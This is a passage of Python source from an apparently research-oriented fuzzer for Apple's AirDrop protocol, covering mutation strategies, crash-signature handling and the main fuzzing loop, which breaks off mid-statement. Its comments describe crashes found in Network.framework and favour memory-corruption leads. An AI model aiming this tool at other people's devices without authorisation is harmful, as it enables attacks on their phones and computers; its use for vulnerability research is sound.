                            "SenderID": str(_uuid.uuid4()).upper(),
                        },
                        origin="mutated",
                    )
                    discover.sequence_steps = [inp]
                    discover.mutation_log = list(inp.mutation_log) + ["seq:discover→ask"]
                    return discover
                else:
                    # Append Upload step after Ask
                    tid = None
                    if isinstance(inp.plist_data, dict):
                        tid_obj = inp.plist_data.get("TransferID", {})
                        if isinstance(tid_obj, dict):
                            tid = tid_obj.get("id")
                    upload = AirDropInput(
                        endpoint="Upload",
                        filename="seqfile.txt",
                        file_content=os.urandom(random.randint(10, 200)),
                        origin="mutated",
                    )
                    if tid:
                        upload.http_headers["X-AirDrop-Transfer-ID"] = tid
                    result = copy.deepcopy(inp)
                    result.sequence_steps = [upload]
                    result.mutation_log.append("seq:ask→upload")
                    return result

            elif inp.endpoint == "Upload":
                tid = str(_uuid.uuid4()).upper()
                ask_plist = {
                    "TransferID": {"id": tid},
                    "TransferType": {"files": {}},
                    "SenderComputerName": "Mac",
                    "BundleID": "com.apple.finder",
                    "SenderModelName": "MacBook Pro",
                    "SenderID": "486ac2a94ac6",
                    "ConvertMediaFormats": False,
                    "Files": [{
                        "FileName": inp.filename or "upload.dat",
                        "FileType": "public.data",
                        "FileSize": len(inp.file_content) if inp.file_content else 100,
                        "FileBomPath": f"./{inp.filename or 'upload.dat'}",
                        "FileIsDirectory": False,
                    }],
                    "Items": [],
                }
                ask = AirDropInput(
                    endpoint="Ask",
                    plist_data=ask_plist,
                    origin="mutated",
                )

                if random.random() < 0.3:
                    # Full chain: Discover → Ask → Upload
                    discover = AirDropInput(
                        endpoint="Discover",
                        plist_data={
                            "SenderComputerName": "Mac",
                            "BundleID": "com.apple.finder",
                        },
                        origin="mutated",
                    )
                    upload_copy = copy.deepcopy(inp)
                    upload_copy.http_headers["X-AirDrop-Transfer-ID"] = tid
                    discover.sequence_steps = [ask, upload_copy]
                    discover.mutation_log = list(inp.mutation_log) + ["seq:discover→ask→upload"]
                    return discover
                else:
                    # Ask → Upload
                    upload_copy = copy.deepcopy(inp)
                    upload_copy.http_headers["X-AirDrop-Transfer-ID"] = tid
                    ask.sequence_steps = [upload_copy]
                    ask.mutation_log = list(inp.mutation_log) + ["seq:ask→upload"]
                    return ask

            elif inp.endpoint == "Discover":
                tid = str(_uuid.uuid4()).upper()
                ask_plist = {
                    "TransferID": {"id": tid},
                    "TransferType": {"files": {}},
                    "SenderComputerName": "Mac",
                    "BundleID": "com.apple.finder",
                    "SenderModelName": "MacBook Pro",
                    "SenderID": "486ac2a94ac6",
                    "ConvertMediaFormats": False,
                    "Files": [{
                        "FileName": "seqdiscover.txt",
                        "FileType": "public.data",
                        "FileSize": 50,
                        "FileBomPath": "./seqdiscover.txt",
                        "FileIsDirectory": False,
                    }],
                    "Items": [],
                }
                ask = AirDropInput(
                    endpoint="Ask",
                    plist_data=ask_plist,
                    origin="mutated",
                )

                if random.random() < 0.4:
                    # Discover → Ask → Upload chain
                    upload = AirDropInput(
                        endpoint="Upload",
                        filename="seqdiscover.txt",
                        file_content=os.urandom(random.randint(10, 200)),
                        http_headers={"X-AirDrop-Transfer-ID": tid},
                        origin="mutated",
                    )
                    result = copy.deepcopy(inp)
                    result.sequence_steps = [ask, upload]
                    result.mutation_log.append("seq:discover→ask→upload")
                    return result
                else:
                    # Discover → Ask
                    result = copy.deepcopy(inp)
                    result.sequence_steps = [ask]
                    result.mutation_log.append("seq:discover→ask")
                    return result

        except (RecursionError, Exception):
            pass  # Fall through to return original

        return inp

    def _mutate_sequence_step(self, inp: AirDropInput, corpus: Corpus) -> AirDropInput:
        """Mutate a random step within a protocol sequence.

        V14: When fuzzing sequence inputs, we pick one step and apply a
        normal mutation layer to it. The other steps stay as-is, preserving
        the protocol flow structure while exploring mutations within it.
        """
        try:
            result = copy.deepcopy(inp)
            all_steps = [result] + result.sequence_steps
            step_idx = random.randint(0, len(all_steps) - 1)
            target_step = all_steps[step_idx]

            # Pick and apply a mutation layer to this step
            layer = self._pick_layer(target_step)
            mutated_step = self._apply_layer(layer, target_step, corpus)
            if mutated_step is None:
                mutated_step = target_step

            # Replace the step in the sequence
            if step_idx == 0:
                # Mutated the primary step
                mutated_step.sequence_steps = result.sequence_steps
                mutated_step.origin = "mutated"
                mutated_step.mutation_log.append(f"seq_step:0/{len(all_steps)}:{layer}")
                return mutated_step
            else:
                # Mutated a sequence step
                result.sequence_steps[step_idx - 1] = mutated_step
                result.origin = "mutated"  # V15: ensure origin is set
                result.mutation_log.append(f"seq_step:{step_idx}/{len(all_steps)}:{layer}")
                return result
        except (RecursionError, Exception):
            return copy.deepcopy(inp)

    def _post_encode_corrupt(self, inp: AirDropInput) -> AirDropInput:
        """V15: Post-encode wire-byte corruption.

        Encode the structured input to its final wire format, then apply
        1-4 random byte corruptions. This reaches parser error-handling
        code that structured mutations cannot:
        - bplist00 magic → incorrect format detection
        - bplist trailer corruption → offset table confusion
        - CPIO 070707 magic → archive parse failure paths
        - DVZip chunk length → zlib inflate error paths
        - HTTP Content-Length desync → body framing bugs
        - HTTP header corruption → request parsing errors

        The corrupted wire bytes are stored in raw_bytes, bypassing normal
        encoding (which would overwrite the corruption).
        """
        from .protocol.encoder import encode_input

        result = copy.deepcopy(inp)
        try:
            wire = encode_input(result)
            if not wire or len(wire) < 10:
                return result

            data = bytearray(wire)
            n_corruptions = random.randint(1, 4)
            for _ in range(n_corruptions):
                op = random.choice(["bitflip", "byteflip", "zero", "ff",
                                    "interesting", "delete", "insert"])
                if op == "bitflip":
                    pos = random.randint(0, len(data) - 1)
                    data[pos] ^= (1 << random.randint(0, 7))
                elif op == "byteflip":
                    pos = random.randint(0, len(data) - 1)
                    data[pos] ^= 0xFF
                elif op == "zero":
                    pos = random.randint(0, len(data) - 1)
                    span = random.randint(1, min(4, len(data) - pos))
                    data[pos:pos + span] = b"\x00" * span
                elif op == "ff":
                    pos = random.randint(0, len(data) - 1)
                    span = random.randint(1, min(4, len(data) - pos))
                    data[pos:pos + span] = b"\xff" * span
                elif op == "interesting":
                    pos = random.randint(0, len(data) - 1)
                    data[pos] = random.choice([0, 1, 0x7f, 0x80, 0xff, 0xfe])
                elif op == "delete" and len(data) > 20:
                    pos = random.randint(0, len(data) - 2)
                    span = random.randint(1, min(8, len(data) - pos - 1))
                    del data[pos:pos + span]
                elif op == "insert":
                    pos = random.randint(0, len(data))
                    data[pos:pos] = bytes([random.randint(0, 255)
                                           for _ in range(random.randint(1, 4))])

            result.raw_bytes = bytes(data)
            result.mutation_log.append(f"post_encode_corrupt:{n_corruptions}ops")
        except Exception:
            pass  # Encoding failed — return unmodified input
        return result

    # ── V9: MOpt adaptive weight tracking ─────────────────────────

    def record_layer_result(self, layer: str, found_new: bool):
        """Record whether a mutation layer produced new coverage.
        
        V9: MOpt weight rewriting DISABLED — it destroys the carefully tuned
        V8 endpoint-specific weight ratios after only 500 execs. The static
        weights already reflect months of empirical tuning. Keeping the
        tracking for diagnostics but not rewriting _base_weights.
        """
        # V10: MOpt adaptive tracking re-enabled with safeguards.
        # Now only adjusts weights after 2000 execs (enough data) and
        # blends 80/20 with base weights to prevent drift.
        self._layer_attempts[layer] = self._layer_attempts.get(layer, 0) + 1
        if found_new:
            self._layer_hits[layer] = self._layer_hits.get(layer, 0) + 1
        self._mopt_update_counter += 1
        if self._mopt_update_counter >= self._mopt_update_interval:
            total_attempts = sum(self._layer_attempts.values())
            if total_attempts >= 2000:  # only reweight after enough data
                self._recompute_mopt_weights()
            self._mopt_update_counter = 0

    def _recompute_mopt_weights(self):
        """Recompute layer weights based on empirical success rates (MOpt).

        Uses exponential moving average of hit rates. Layers that discover
        more edges get higher weight, with a 5% floor to prevent starvation.
        """
        if not self._layer_attempts:
            return

        total_attempts = sum(self._layer_attempts.values())
        if total_attempts < 100:
            return  # Not enough data yet

        new_weights = {}
        for layer in self._base_weights:
            attempts = self._layer_attempts.get(layer, 0)
            hits = self._layer_hits.get(layer, 0)
            if attempts > 0:
                # Success rate scaled to weight
                rate = hits / attempts
                # Blend: 70% empirical + 30% base weight (prevents drift)
                base = self._base_weights[layer]
                new_weight = max(5, int(rate * 500 * 0.7 + base * 0.3))
                new_weights[layer] = new_weight
            else:
                new_weights[layer] = max(5, self._base_weights[layer])

        self._base_weights.update(new_weights)

        # Reset counters for next window (sliding window)
        for layer in self._layer_attempts:
            self._layer_attempts[layer] = self._layer_attempts.get(layer, 0) // 2
            self._layer_hits[layer] = self._layer_hits.get(layer, 0) // 2

    def update_stall(self, current_edges: int):
        """Time-based stall detection — track wall-clock seconds since last new edge."""
        now = time.time()
        if current_edges > self._last_edge_count:
            # New edges found — reset stall
            self._last_edge_count = current_edges
            self._last_edge_time = now
            self._stall_seconds = 0.0
            self._needs_restart = False
            self._needs_reseed = False
            self._layer_rotation = 0
            self._stack_rate = 0.02  # reset to base
        else:
            self._stall_seconds = now - self._last_edge_time

            # Stall-triggered restart: when no new edges for 120s, signal restart
            if self._stall_seconds > 120 and not self._needs_restart:
                self._needs_restart = True
                self._needs_reseed = True

            # Adaptive layer rotation: every 60s of stall, shift weight emphasis
            rotation_idx = int(self._stall_seconds / 60)
            if rotation_idx != self._layer_rotation:
                self._layer_rotation = rotation_idx

            # Gentle stacking increase: cap at 5%
            if self._stall_seconds > 60:
                self._stack_rate = min(0.05, 0.02 + self._stall_seconds * 0.00005)

    @property
    def stall_needs_restart(self) -> bool:
        """Check if stall detection requests a restart."""
        return self._needs_restart

    @property
    def stall_needs_reseed(self) -> bool:
        """Check if post-restart reseed is needed."""
        return self._needs_reseed

    def acknowledge_restart(self):
        """Called after stall-restart is performed."""
        self._needs_restart = False
        self._last_edge_time = time.time()
        self._stall_seconds = 0.0

    def acknowledge_reseed(self):
        """Called after reseed is performed."""
        self._needs_reseed = False

    def _pick_layer(self, inp: AirDropInput) -> str:
        """Pick mutation layer based on endpoint, weights, and stall rotation.

        V21: HTTP weight boosted significantly. V20 crash analysis proved
        that HTTP-layer mutations trigger bugs in Network.framework's
        nw_protocol_http1 parser (C2: SIGSEGV, C3: SIGTRAP), which is
        shared by ALL processes on macOS/iOS — not just sharingd.
        These are the highest-value findings, not "DoS-only" as V19 assumed.
        """
        if inp.endpoint in ("Discover", "Ask"):
            weights = dict(self._base_weights)
            weights["cpio"] = 2
            weights["dvzip"] = 2
            weights["bplist"] = 16   # V19: bplist type confusion on valid EP
            weights["plist"] = 14    # V19: plist field fuzzing on valid EP
            weights["der"] = 12      # V19: DER cert parser is deep surface
            weights["havoc"] = 10    # V19: reduced — less random, more structured
            weights["http"] = 18     # V21: BOOSTED — Network.fw HTTP parser bugs (was 6)
            weights["memcorrupt"] = 28  # V21: slightly reduced to make room for HTTP
        elif inp.endpoint == "Upload":
            weights = dict(self._base_weights)
            weights["plist"] = 1
            weights["bplist"] = 1
            weights["der"] = 1      # DER not relevant for Upload
            weights["cpio"] = 16     # V19: deep CPIO parsing surface
            weights["dvzip"] = 12    # V19: DVZip decompression bugs
            weights["http"] = 16     # V21: BOOSTED — chunked TE + CL attacks (was 10)
            weights["memcorrupt"] = 28  # V21: CPIO/DVZip memory corruption
            weights["havoc"] = 12
        else:
            weights = dict(self._base_weights)

        # V15: XPC mode — activate XPC mutator, reduce HTTP/DVZip/CPIO weight
        # (those layers are irrelevant when fuzzing via Mach IPC)
        if getattr(self, '_xpc_mode', False):
            weights["xpc"] = 28      # Primary attack surface in XPC mode
            weights["http"] = 0      # No HTTP layer in XPC transport
            weights["cpio"] = 3      # CPIO less relevant via XPC
            weights["dvzip"] = 2     # DVZip not used in XPC path
            weights["plist"] = 22    # Plist still important (XPC payload is plist)
            weights["bplist"] = 12   # bplist corruption still hits parser
            weights["der"] = 10      # DER in SenderRecordData
            weights["havoc"] = 18    # Byte-level exploration

        # Adaptive layer rotation during stall:
        # Boost under-explored layers cyclically (every 60s of stall)
        if self._layer_rotation > 0:
            rotation_targets = ["dvzip", "http", "bplist", "cpio", "havoc", "plist", "der", "memcorrupt", "xpc"]
            boost_idx = (self._layer_rotation - 1) % len(rotation_targets)
            boost_layer = rotation_targets[boost_idx]
            weights[boost_layer] = weights.get(boost_layer, 10) + 20

        # Remove layers with zero weight
        layers = [l for l in weights if weights[l] > 0]
        w = [weights[l] for l in layers]
        return random.choices(layers, weights=w, k=1)[0]


# ─── Stats Display ────────────────────────────────────────────

class StatusDisplay:
    """AFL-style terminal status display."""

    def __init__(self):
        self._start_time = time.time()
        self._last_print = 0

    def update(self, corpus: Corpus, scheduler: Scheduler,
               last_entry: Optional[CorpusEntry] = None,
               extra_info: str = ""):
        """Print status line (rate-limited to 1/sec)."""
        now = time.time()
        if now - self._last_print < 1.0:
            return
        self._last_print = now

        stats = corpus.stats()
        sched = scheduler.stats()
        elapsed = now - self._start_time
        hours = int(elapsed // 3600)
        mins = int((elapsed % 3600) // 60)
        secs = int(elapsed % 60)

        line = (
            f"\r\033[2K"
            f"[{hours:02d}:{mins:02d}:{secs:02d}] "
            f"corpus: {stats['corpus_size']:<5d} "
            f"edges: {stats['total_edges']:<6d} "
            f"execs: {stats['total_execs']:<8d} "
            f"speed: {stats['execs_per_sec']:.1f}/s "
            f"crashes: {stats['crashes']:<3d} "
            f"hangs: {stats['hangs']:<3d} "
            f"cycle: {sched['cycle']:<3d} "
            f"{extra_info}"
        )
        sys.stdout.write(line)
        sys.stdout.flush()

    def banner(self, mode: str, target_info: dict):
        """Print startup banner."""
        print()
        print("=" * 70)
        print("  AirFuzz — Coverage-guided AirDrop Protocol Fuzzer")
        print("=" * 70)
        print(f"  Mode:     {mode}")
        if "pid" in target_info:
            print(f"  Target:   sharingd (PID {target_info['pid']})")
        if "target" in target_info:
            print(f"  AWDL:     [{target_info['target']}]:{target_info.get('port', 8770)}")
        if "hooks" in target_info:
            stalker_str = " (+Stalker)" if target_info.get("stalker") else ""
            inprocess_str = " (+InProcess)" if target_info.get("inprocess") else ""
            print(f"  Hooks:    {target_info['hooks']} functions{stalker_str}{inprocess_str}")
        if "module" in target_info and target_info["module"]:
            mod = target_info["module"]
            if isinstance(mod, dict) and "main" in mod:
                print(f"  Module:   {mod['main'].get('name')} "
                      f"({mod['main'].get('size', 0) // 1024}KB)")
        print(f"  Time:     {time.strftime('%Y-%m-%d %H:%M:%S')}")
        print("=" * 70)
        print()

    def final_report(self, corpus: Corpus, scheduler: Scheduler):
        """Print final summary."""
        stats = corpus.stats()
        elapsed = time.time() - self._start_time
        print("\n")
        print("=" * 70)
        print("  AirFuzz — Final Report")
        print("=" * 70)
        avg_speed = stats['total_execs'] / max(elapsed, 0.01)
        print(f"  Duration:      {elapsed:.1f}s")
        print(f"  Total execs:   {stats['total_execs']}")
        print(f"  Avg speed:     {avg_speed:.1f}/s")
        print(f"  Corpus size:   {stats['corpus_size']}")
        print(f"  Total edges:   {stats['total_edges']}")
        print(f"  Crashes:       {stats['crashes']}")
        print(f"  Hangs:         {stats['hangs']}")
        print(f"  Max depth:     {stats['max_depth']}")
        crash_skips = getattr(self, '_crash_avoidance_skips', 0)
        if crash_skips:
            print(f"  Crash avoids:  {crash_skips}")
        print(f"  Scheduler:     {scheduler.stats()['strategy']} "
              f"(cycle {scheduler.cycle})")
        print(f"  Output:        {corpus.output_dir}")
        print("=" * 70)
        print()


# ─── Main Fuzzer Loop ────────────────────────────────────────

class AirFuzz:
    """The main fuzzer controller."""

    def __init__(self, mode: str = "local", target_ip: str = None,
                 port: int = 8770, interface: str = "awdl0",
                 output_dir: str = "./airfuzz_output",
                 strategy: str = "fast",
                 timeout: float = 10,
                 max_execs: int = 0,
                 max_time: int = 0,
                 stalker_js: str = None,
                 resume: str = None,
                 seed_dirs: list = None,
                 use_stalker: bool = True):
        self.mode = mode
        self.target_ip = target_ip
        self.port = port
        self.interface = interface
        self.output_dir = output_dir
        self.timeout = timeout
        self.max_execs = max_execs
        self.max_time = max_time
        self.stalker_js = stalker_js
        self.use_stalker = use_stalker

        # Components (initialized in setup)
        self.corpus = Corpus(output_dir)
        self.scheduler = Scheduler(self.corpus, Strategy(strategy))
        self.engine = MutationEngine()
        self.display = StatusDisplay()
        self.executor = None
        self._running = False
        self._resume_dir = resume
        self._seed_dirs = seed_dirs or []

        # Crash signature avoidance: fingerprints of known crash-inducing patterns
        # to skip during fuzzing (saves crash recovery time)
        self._crash_avoidance_sigs: list[dict] = []
        self._crash_avoidance_skips = 0

    def setup(self):
        """Initialize targets, load/generate seeds."""
        # Set up target executor
        if self.mode == "local":
            from .targets.macos_local import MacOSLocalExecutor
            self.executor = MacOSLocalExecutor(
                target=self.target_ip,
                port=self.port, interface=self.interface,
                timeout=self.timeout, stalker_js=self.stalker_js,
                use_stalker=self.use_stalker,
            )
            target_info = self.executor.setup()

        elif self.mode == "inprocess":
            from .targets.inprocess import InProcessExecutor
            self.executor = InProcessExecutor(
                target=self.target_ip,
                port=self.port, interface=self.interface,
                timeout=self.timeout,
                use_stalker=self.use_stalker,
            )
            target_info = self.executor.setup()

        elif self.mode == "remote":
            if not self.target_ip:
                raise ValueError("Remote mode requires --target IP")
            from .targets.ios_remote import iOSRemoteExecutor
            self.executor = iOSRemoteExecutor(
                self.target_ip, self.port, self.interface, self.timeout,
            )
            target_info = self.executor.setup()

        elif self.mode == "safe":
            from .targets.macos_safe import MacOSSafeExecutor
            self.executor = MacOSSafeExecutor(
                target=self.target_ip,
                port=self.port, interface=self.interface,
                timeout=self.timeout,
            )
            target_info = self.executor.setup()

        elif self.mode == "xpc":
            from .targets.xpc_local import XPCLocalExecutor
            self.executor = XPCLocalExecutor(
                target=self.target_ip,
                port=self.port, interface=self.interface,
                timeout=self.timeout,
            )
            target_info = self.executor.setup()
            # V15: Enable XPC mutation layer
            self.engine._xpc_mode = True

        elif self.mode == "differential":
            if not self.target_ip:
                raise ValueError("Differential mode requires --target IP")
            from .targets.macos_local import MacOSLocalExecutor
            from .targets.ios_remote import iOSRemoteExecutor
            from .targets.differential import DifferentialExecutor
            macos = MacOSLocalExecutor(
                target=self.target_ip,
                port=self.port, interface=self.interface,
                timeout=self.timeout, stalker_js=self.stalker_js,
            )
            ios = iOSRemoteExecutor(
                self.target_ip, self.port, self.interface, self.timeout,
            )
            self.executor = DifferentialExecutor(macos, ios)
            target_info = self.executor.setup()

        elif self.mode == "kernel":
            from .targets.kernel import KernelExecutor
            self.executor = KernelExecutor(
                target=self.target_ip,
                interface=self.interface,
                timeout=self.timeout,
                output_dir=self.output_dir,
                duration=self.max_time or 3600,
            )
            target_info = self.executor.setup()

        else:
            raise ValueError(f"Unknown mode: {self.mode}")

        # Print banner
        self.display.banner(self.mode, target_info)

        # Kernel mode uses its own packet generation — skip corpus/seeds
        if self.mode == "kernel":
            return

        # Load or generate seeds
        if self._resume_dir:
            print(f"  Resuming from {self._resume_dir}...")
            self.corpus.load(self._resume_dir)
            print(f"  Loaded {self.corpus.size} entries")
        else:
            seeds = generate_seeds()
            print(f"  Seeding corpus with {len(seeds)} inputs...")
            for inp in seeds:
                self.corpus.add_seed(inp)
            print(f"  Corpus size: {self.corpus.size}")

        # Import extra seeds from crash/hang directories
        if self._seed_dirs:
            import pickle, os
            extra = 0
            for d in self._seed_dirs:
                if not os.path.isdir(d):
                    print(f"  [!] Seed dir not found: {d}")
                    continue
                for f in sorted(os.listdir(d)):
                    if not f.endswith('.pkl'):
                        continue
                    try:
                        with open(os.path.join(d, f), 'rb') as fh:
                            entry = pickle.load(fh)
                        inp = entry.input if hasattr(entry, 'input') else entry
                        self.corpus.add_seed(inp)
                        extra += 1
                    except Exception as e:
                        print(f"  [!] Failed to load {f}: {e}")
            if extra:
                print(f"  Imported {extra} extra seeds from {len(self._seed_dirs)} dir(s)")
                print(f"  Total corpus size: {self.corpus.size}")

        # Run seeds to establish baseline coverage (local/differential only)
        if self.mode in ("local", "safe", "differential", "inprocess", "xpc"):
            self._run_seeds()

    def _run_seeds(self):
        """Execute all seeds to collect baseline coverage."""
        print("\n  Running seed corpus for baseline coverage...")
        for entry in list(self.corpus.entries):
            if self.mode == "differential":
                result = self.executor.execute(entry.input)
                # DifferentialExecutor returns DiffResult
                bitmap = result.macos_bitmap
                response = result.macos_response
            else:
                response, bitmap = self.executor.execute(entry.input)

            # Update corpus coverage and populate _seen_hashes for dedup
            if bitmap.edge_count() > 0:
                self.corpus.virgin.update(bitmap)
                entry.edge_count = bitmap.edge_count()
                entry.bitmap_hash = bitmap.hash()
                self.corpus._seen_hashes.add(bitmap.hash())
            self.corpus._total_execs += 1

        print(f"  Baseline: {self.corpus.virgin.total_edges_found()} edges")

    # ─── Crash Signature Avoidance ───────────────────────────

    def _read_latest_ips_signal(self, target_pid: int) -> str:
        """Read the latest .ips crash report to determine actual signal type.

        Returns 'SIGSEGV', 'SIGTRAP', or 'unknown'.
        """
        import glob
        import json as _json
        try:
            ips_dir = os.path.expanduser("~/Library/Logs/DiagnosticReports")
            ips_files = sorted(
                glob.glob(os.path.join(ips_dir, "sharingd-*.ips")),
                key=os.path.getmtime, reverse=True
            )
            # Check the 3 most recent .ips files (crash may take a moment to write)
            for ips_path in ips_files[:3]:
                # Only consider files created in the last 30 seconds
                if time.time() - os.path.getmtime(ips_path) > 30:
                    continue
                try:
                    with open(ips_path, "r") as f:
                        first_line = f.readline()
                        header = _json.loads(first_line)
                        # Check PID matches
                        pid = header.get("pid", 0)
                        if pid != target_pid and target_pid != 0:
                            continue
                        # Read rest for exception info
                        rest = f.read()
                        body = _json.loads(rest)
                        exc = body.get("exception", {})
                        signal_name = exc.get("signal", "")
                        if "SEGV" in signal_name or "SIGSEGV" in signal_name:
                            faulting_thread = body.get("faultingThread", -1)
                            threads = body.get("threads", [])
                            crash_fn = ""
                            if 0 <= faulting_thread < len(threads):
                                frames = threads[faulting_thread].get("frames", [])
                                if frames:
                                    crash_fn = frames[0].get("symbol", "")
                            return f"SIGSEGV:{crash_fn}" if crash_fn else "SIGSEGV"
                        elif "TRAP" in signal_name or "SIGTRAP" in signal_name:
                            return "SIGTRAP"
                        elif signal_name:
                            return signal_name
                except Exception:
                    continue
        except Exception:
            pass
        return "unknown"

    def _record_crash_signature(self, inp: AirDropInput, crashed_pid: int = 0):
        """Record a crash-inducing input's key features for future avoidance.

        V18d: Reads actual .ips crash report to determine real signal type
        instead of guessing from mutation patterns. SIGSEGV crashes get
        low skip probability (we want MORE of those), SIGTRAP gets 98%.
        """
        mutation_types = set()
        for log_entry in (inp.mutation_log or []):
            prefix = log_entry.split(":")[0] if ":" in log_entry else log_entry
            mutation_types.add(prefix)

        # V18d: Read actual .ips file to determine real signal type
        actual_signal = self._read_latest_ips_signal(crashed_pid)

        if "SIGSEGV" in actual_signal:
            is_sigtrap = False
            skip_p = 0.40  # Keep exploring SIGSEGV-nearby space
        elif actual_signal == "SIGTRAP":
            is_sigtrap = True
            skip_p = 0.98  # Aggressively skip — these are just assertion failures
        else:
            # Unknown — use heuristic as fallback
            is_sigtrap = (
                not inp.raw_bytes and
                mutation_types <= {"plist", "bplist", "havoc"} and
                "http" not in mutation_types and
                "memcorrupt" not in mutation_types
            )
            skip_p = 0.95 if is_sigtrap else 0.70

        sig = {
            "endpoint": inp.endpoint,
            "plist_keys": frozenset(inp.plist_data.keys()) if isinstance(inp.plist_data, dict) else frozenset(),
            "size_bucket": inp.size() // 64,  # 64-byte granularity
            "has_cpio": bool(inp.cpio_entries),
            "has_raw": bool(inp.raw_bytes),
            "raw_prefix": (inp.raw_bytes[:16] if inp.raw_bytes else b""),
            "mutation_types": frozenset(mutation_types),
            "actual_signal": actual_signal,
            "is_likely_sigtrap": is_sigtrap,
            "skip_probability": skip_p,
        }

        # Don't add duplicate signatures
        for existing in self._crash_avoidance_sigs:
            if (existing["endpoint"] == sig["endpoint"] and
                    existing["plist_keys"] == sig["plist_keys"] and
                    abs(existing["size_bucket"] - sig["size_bucket"]) <= 2):
                # Update skip probability if actual signal is now known
                if actual_signal != "unknown" and existing.get("actual_signal") == "unknown":
                    existing["actual_signal"] = actual_signal
                    existing["skip_probability"] = skip_p
                return

        self._crash_avoidance_sigs.append(sig)
        crash_type = f"{actual_signal}" if actual_signal != "unknown" else (
            "SIGTRAP(likely)" if is_sigtrap else "SIGSEGV(possible)"
        )
        if len(self._crash_avoidance_sigs) <= 15:
            keys = list(sig["plist_keys"])[:5]
            print(f"  [*] Crash sig [{crash_type}]: {sig['endpoint']} "
                  f"keys={keys} mutations={list(mutation_types)} "
                  f"skip_p={sig['skip_probability']:.0%}")

    def _should_skip_for_crash_avoidance(self, inp: AirDropInput) -> bool:
        """Check if input matches a known crash signature.

        Returns True if the input is structurally very similar to a previous
        crash — meaning it would likely re-trigger the same crash, wasting
        time on recovery instead of finding new bugs.

        V18d: Relaxed matching for SIGTRAP signatures — any non-raw input to
        the same endpoint gets skipped 98% since plist parsing consistently
        triggers SIGTRAP regardless of specific keys/size.
        """
        if not self._crash_avoidance_sigs:
            return False

        inp_ep = inp.endpoint
        inp_keys = frozenset(inp.plist_data.keys()) if isinstance(inp.plist_data, dict) else frozenset()
        inp_bucket = inp.size() // 64
        inp_has_cpio = bool(inp.cpio_entries)
        inp_has_raw = bool(inp.raw_bytes)

        # V19: SIGTRAP only triggers on UNKNOWN endpoints with body.
        # Valid endpoints (Discover/Ask/Upload) should NEVER be blanket-skipped.
        # Only skip if the input targets a non-standard endpoint.
        VALID_ENDPOINTS = {"Discover", "Ask", "Upload"}
        if inp_ep in VALID_ENDPOINTS:
            # Valid endpoint — never blanket-skip. The SIGTRAP bug is
            # endpoint-routing only, not in the body parser. Let all
            # valid-endpoint mutations through to find real memory bugs.
            pass  # Fall through to per-signature matching below
        else:
            # Unknown endpoint — this WILL trigger V1 SIGTRAP. Skip 99%.
            has_sigtrap_sigs = any(
                sig.get("actual_signal") == "SIGTRAP"
                for sig in self._crash_avoidance_sigs
            )
            if has_sigtrap_sigs:
                if random.random() < 0.99:
                    self._crash_avoidance_skips += 1
                    return True

        for sig in self._crash_avoidance_sigs:
            # Must match endpoint
            if sig["endpoint"] != inp_ep:
                continue

            # Must share most plist keys (Jaccard > 0.5 — relaxed)
            sig_keys = sig["plist_keys"]
            if sig_keys or inp_keys:
                intersection = len(sig_keys & inp_keys)
                union = len(sig_keys | inp_keys)
                if union > 0 and intersection / union < 0.5:
                    continue

            # Must be in similar size range (±4 buckets = ±256 bytes)
            if abs(sig["size_bucket"] - inp_bucket) > 4:
                continue

            # Must match structural features
            if sig["has_cpio"] != inp_has_cpio:
                continue

            # Raw bytes: only skip if prefixes match (different HTTP = different bugs)
            if inp_has_raw and sig["has_raw"] and sig["raw_prefix"]:
                inp_prefix = inp.raw_bytes[:16] if inp.raw_bytes else b""
                if inp_prefix[:4] != sig["raw_prefix"][:4]:
                    continue  # Different HTTP framing — let it through

            # V18d: Use per-signature skip probability
            skip_p = sig.get("skip_probability", 0.7)
            import random
            if random.random() < skip_p:
                self._crash_avoidance_skips += 1
                return True
            return False

        return False

    def run(self):
        """Main fuzzing loop."""
        # Kernel mode has its own fuzzing loop — delegate directly
        if self.mode == "kernel":
            print("\n  Starting kernel fuzzer (bypass protocol loop)...\n")
            self.executor.run()
            return

        self._running = True
        start_time = time.time()
        # Reset display timer to match the fuzzing loop timer
        self.display._start_time = start_time

        # Periodic restart: force sharingd restart every N seconds to prevent
        # memory bloat and state accumulation that causes speed degradation
        PERIODIC_RESTART_INTERVAL = 240  # 4 minutes (was 2 — restarts cost ~3s each)
        last_restart_time = time.time()
        last_restart_execs = 0
        peak_speed = 0.0

        # Signal handler for clean shutdown
        def handle_signal(sig, frame):
            print("\n\n  [*] Shutting down...")
            self._running = False

        signal.signal(signal.SIGINT, handle_signal)
        signal.signal(signal.SIGTERM, handle_signal)

        print("\n  Fuzzing started. Press Ctrl+C to stop.\n")

        try:
            while self._running:
                # Check termination conditions
                stats = self.corpus.stats()
                if self.max_execs > 0 and stats["total_execs"] >= self.max_execs:
                    print(f"\n  Reached max executions: {self.max_execs}")
                    break
                if self.max_time > 0 and (time.time() - start_time) >= self.max_time:
                    print(f"\n  Reached max time: {self.max_time}s")
                    break

                # 1. Pick seed from queue (with forced exploration)
                # V9: Every 200 iterations, force-pick a random corpus entry
                # (bypassing scheduler priority) to ensure underexplored
                # endpoints/seeds get periodic attention. Prevents Upload
                # starvation when Discover seeds dominate the scheduler.
                if stats["total_execs"] % 200 == 0 and len(self.corpus.entries) > 1:
                    import random as _rng
                    entry = _rng.choice(self.corpus.entries)
                else:
                    entry = self.scheduler.next()
                if entry is None:
                    time.sleep(0.1)
                    continue

                # Periodic proactive restart to prevent speed degradation
                now = time.time()
                elapsed_since_restart = now - last_restart_time
                execs_since_restart = stats["total_execs"] - last_restart_execs

                # Track peak speed (measured over restart intervals)
                if elapsed_since_restart > 30 and execs_since_restart > 0:
                    current_speed = execs_since_restart / elapsed_since_restart
                    if current_speed > peak_speed:
                        peak_speed = current_speed

                # Force restart conditions:
                # 1. Periodic interval (5 min)
                # 2. Speed drop below 50% of peak
                # 3. Stall-triggered restart (no new edges for 120s)
                need_restart = False
                restart_reason = ""
                if elapsed_since_restart >= PERIODIC_RESTART_INTERVAL:
                    need_restart = True
                    restart_reason = "periodic"
                elif peak_speed > 5 and elapsed_since_restart > 60:
                    current_speed = execs_since_restart / elapsed_since_restart
                    if current_speed < peak_speed * 0.5:
                        need_restart = True
                        restart_reason = "speed_drop"
                elif self.engine.stall_needs_restart:
                    need_restart = True
                    restart_reason = f"stall ({self.engine._stall_seconds:.0f}s)"

                if need_restart and hasattr(self.executor, '_reattach_frida'):
                    interval_speed = execs_since_restart / max(elapsed_since_restart, 1)
                    print(f"\n  [*] Restart [{restart_reason}] (interval speed: {interval_speed:.1f}/s, peak: {peak_speed:.1f}/s)")
                    try:
